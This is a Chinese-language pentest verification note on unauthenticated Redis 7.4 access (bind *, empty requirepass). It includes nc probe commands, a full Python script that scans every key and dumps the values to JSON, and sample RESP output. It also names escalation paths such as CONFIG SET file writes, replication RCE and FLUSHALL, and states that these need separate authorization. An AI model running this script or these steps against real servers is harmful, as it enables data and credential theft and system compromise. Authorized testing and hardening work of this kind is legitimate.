# Redis 7.4 未授权访问（bind * + requirepass 为空）

## 0. 结论形态
目标 6379 无口令、对外全绑定。未认证即可：
- 执行 PING / INFO / CONFIG GET / CONFIG SET（视 rename-command 而定）
- 枚举并读取全部业务键（KEYS/SCAN + GET/HGETALL）
- 具备作为"写入通道/投递通道"的条件（SET 落数据、CONFIG SET dir/dbfilename 写文件、主从复制 RCE 前置）

## 1. 前置条件
- 网络可达 6379（直连，或从同网段已控容器/跳板发起）
- Redis 侧 `bind *`（或 0.0.0.0）且 `requirepass` 为空
- 未开启 protected-mode 的拒绝（或已配 bind 使其放行）

## 2. 快速判定（三步，缺一不可）
```bash
# ① 存活 + 是否免认证
printf '*1\r\n$4\r\nPING\r\n' | nc -w3 <IP> 6379
#   +PONG                     → 无认证，继续
#   -NOAUTH Authentication required. → 有口令，本条不适用

# ② 口令配置（空串 = 无口令）
printf '*2\r\n$6\r\nCONFIG\r\n$3\r\nGET\r\n' >/dev/null  # 实际用下面的 python 更稳
# 期望 RESP：*2\r\n$11\r\nrequirepass\r\n$0\r\n\r\n

# ③ 版本与监听面
# INFO server 期望含：redis_version:7.4.9 / listener0:name=tcp,bind=*,bind=-::*
```

## 3. 一次性收口脚本
```python
#!/usr/bin/env python3
# redis_unauth.py  <host> [port]
# 只读：PING / CONFIG GET / INFO / DBSIZE / SCAN / TYPE+GET
import socket, sys, json, time

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 6379

class R:
    def __init__(s, h, p, t=5):
        s.s = socket.create_connection((h, p), timeout=t)
        s.buf = b""

    def cmd(s, *args):
        out = b"*%d\r\n" % len(args)
        for a in args:
            a = a if isinstance(a, bytes) else str(a).encode()
            out += b"$%d\r\n%s\r\n" % (len(a), a)
        s.s.sendall(out)
        return s.read()

    def _line(s):
        while b"\r\n" not in s.buf:
            d = s.s.recv(65536)
            if not d:
                raise EOFError("connection closed")
            s.buf += d
        line, s.buf = s.buf.split(b"\r\n", 1)
        return line

    def _need(s, n):
        while len(s.buf) < n:
            d = s.s.recv(65536)
            if not d:
                raise EOFError("connection closed")
            s.buf += d

    def read(s):
        line = s._line()
        t, rest = line[:1], line[1:]
        if t == b"+":
            return rest.decode("utf-8", "replace")
        if t == b"-":
            return {"error": rest.decode("utf-8", "replace")}
        if t == b":":
            return int(rest)
        if t == b"$":
            n = int(rest)
            if n == -1:
                return None
            s._need(n + 2)
            v, s.buf = s.buf[:n], s.buf[n + 2:]
            return v.decode("utf-8", "replace")
        if t == b"*":
            n = int(rest)
            if n == -1:
                return None
            return [s.read() for _ in range(n)]
        raise ValueError("bad RESP type %r" % line)


def main():
    r = R(HOST, PORT)
    res = {"target": "%s:%d" % (HOST, PORT)}

    res["PING"] = r.cmd("PING")
    res["requirepass"] = r.cmd("CONFIG", "GET", "requirepass")
    info = r.cmd("INFO", "server")
    if isinstance(info, str):
        for ln in info.splitlines():
            if ln.startswith(("redis_version", "process_id", "listener",
                              "config_file", "executable")):
                print("[INFO]", ln)
        res["INFO_server_head"] = "\n".join(info.splitlines()[:12])

    res["DBSIZE"] = r.cmd("DBSIZE")

    keys, cur = [], "0"
    for _ in range(50):
        rep = r.cmd("SCAN", cur, "COUNT", "200")
        if not isinstance(rep, list):
            break
        cur, batch = rep[0], rep[1]
        keys += batch
        if cur == "0":
            break
    res["keys"] = keys

    vals = {}
    for k in keys[:200]:
        ty = r.cmd("TYPE", k)
        try:
            if ty == "string":
                vals[k] = r.cmd("GET", k)
            elif ty == "hash":
                vals[k] = r.cmd("HGETALL", k)
            elif ty == "list":
                vals[k] = r.cmd("LRANGE", k, 0, 20)
            elif ty == "set":
                vals[k] = r.cmd("SMEMBERS", k)
            elif ty == "zset":
                vals[k] = r.cmd("ZRANGE", k, 0, 20, "WITHSCORES")
        except Exception as e:
            vals[k] = "<err %s>" % e
    res["values"] = vals

    out = "redis_%s_%d.json" % (HOST.replace(":", "_"), PORT)
    with open(out, "w") as f:
        json.dump(res, f, indent=2, ensure_ascii=False)
    print(json.dumps({"PING": res["PING"], "requirepass": res["requirepass"],
                      "DBSIZE": res["DBSIZE"], "keys": keys[:20]}, ensure_ascii=False))
    print("saved ->", out)


if __name__ == "__main__":
    main()
```

## 4. 实测回显（RESP 原文）
```
send "*1\r\n$4\r\nPING\r\n"                     -> "+PONG\r\n"
send "CONFIG GET requirepass\r\n"               -> "*2\r\n$11\r\nrequirepass\r\n$0\r\n\r\n"   (值为空串)
send "INFO server\r\n"                          -> "$630\r\n# Server\r\nredis_version:7.4.9\r\n...
                                                   listener0:name=tcp,bind=*,bind=-::*"
send "DBSIZE\r\n"                               -> ":2\r\n"
send "SCAN 0\r\n"  或 "KEYS *\r\n"              -> "*2\r\n$19\r\nconfig:trial_config\r\n$11\r\nartx_marker\r\n"
send "GET config:trial_config\r\n"              -> 试用配置 JSON（enabled / servers[] / durations）
send "CONFIG GET maxmemory\r\n"                 -> 134217728
```

## 5. 判定与常见坑
| 现象 | 结论 |
|---|---|
| `+PONG` + requirepass 空串 + bind `*` | 成立：未授权访问 |
| `-NOAUTH Authentication required.` | 有口令，本条不适用（可走弱口令验证，≤2 次） |
| `-DENIED ... protected mode` | 服务在 protected-mode，命令被拒，不算漏洞 |
| 能 PING 但 CONFIG 被 `-ERR unknown command` | CONFIG 被 rename-command 禁掉，仍可用 KEYS/GET 读数据 |
| 连接 refused / timeout | 只监听 127.0.0.1 或未对外开放，需容器内/端口转发/SSRF |

## 6. 边界
- 只读验证即可定档；`CONFIG SET dir/dbfilename`、`SLAVEOF/REPLICAOF`、`DEBUG SEGFAULT`、`FLUSHALL` 属写/破坏性操作，需单独授权。
- 键值中的口令、token、密钥在报告与知识库中一律脱敏为 `<REDACTED>`。
